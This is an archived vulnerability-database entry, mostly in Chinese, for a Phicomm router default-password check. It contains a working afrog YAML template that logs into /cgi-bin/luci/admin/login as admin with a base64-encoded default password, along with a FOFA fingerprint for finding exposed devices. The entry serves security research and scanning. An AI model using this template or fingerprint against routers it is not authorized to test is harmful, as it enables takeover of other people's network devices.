---
title: 'phicomm-default-password: Phicomm Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Phicomm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phicomm-default-password.yaml
biupoc_url: https://poc.biu.life/ti/-OHiloImVrNBajCd6zMyZEDrOBNgZetLPEoov_KtzKvEsFAT_KP2nMWTPSMRP8kI2tEy9Qn0MX672gW7
references:
- https://router-network.com/phicomm-router-login
- https://modemly.com/login-to-PHICOMM
- https://www.routerdefaults.org/phicomm
- https://en.ipshu.com/router-brand/PHICOMM
- https://router-network.com/phicomm/k3c
- https://www.cleancss.com/router-default/PHICOMM
- https://www.192-168-1-1-ip.co/phicomm/routers/1321/
- https://www.routerdefaults.org/phicomm/k3c
- https://modemly.com/PHICOMM-K2T-router-setup
- https://www.hardreset.info/devices/phicomm/phicomm-k3c-a1b1b1gb2c1s1vie1/faq/default-password/default-password/
---

# phicomm-default-password: Phicomm Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-OHiloImVrNBajCd6zMyZEDrOBNgZetLPEoov_KtzKvEsFAT_KP2nMWTPSMRP8kI2tEy9Qn0MX672gW7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Phicomm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="-1344736688"

## PoC

```yaml
id: phicomm-default-password

info:
  name: Phicomm Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: icon_hash="-1344736688"
  tags: phicomm,default-password
  created: 2023/10/13

set:
  hosturl: request.url
rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/luci/admin/login
      body: |
        action_mode=apply&action_url={{hosturl}}/cgi-bin/luci/admin/login&username=admin&password=YWRtaW4=
    expression: response.raw_header.ibcontains(b'set-cookie') && response.status == 302 && response.headers["location"].contains("/admin/index")
expression: r0()
```

独立文件：[`pocs/2025/2025_phicomm-default-password-phicomm-default-password.yaml`](../../pocs/2025/2025_phicomm-default-password-phicomm-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phicomm-default-password.yaml
- https://router-network.com/phicomm-router-login
- https://modemly.com/login-to-PHICOMM
- https://www.routerdefaults.org/phicomm
- https://en.ipshu.com/router-brand/PHICOMM
- https://router-network.com/phicomm/k3c
- https://www.cleancss.com/router-default/PHICOMM
- https://www.192-168-1-1-ip.co/phicomm/routers/1321/
- https://www.routerdefaults.org/phicomm/k3c
- https://modemly.com/PHICOMM-K2T-router-setup
- https://www.hardreset.info/devices/phicomm/phicomm-k3c-a1b1b1gb2c1s1vie1/faq/default-password/default-password/
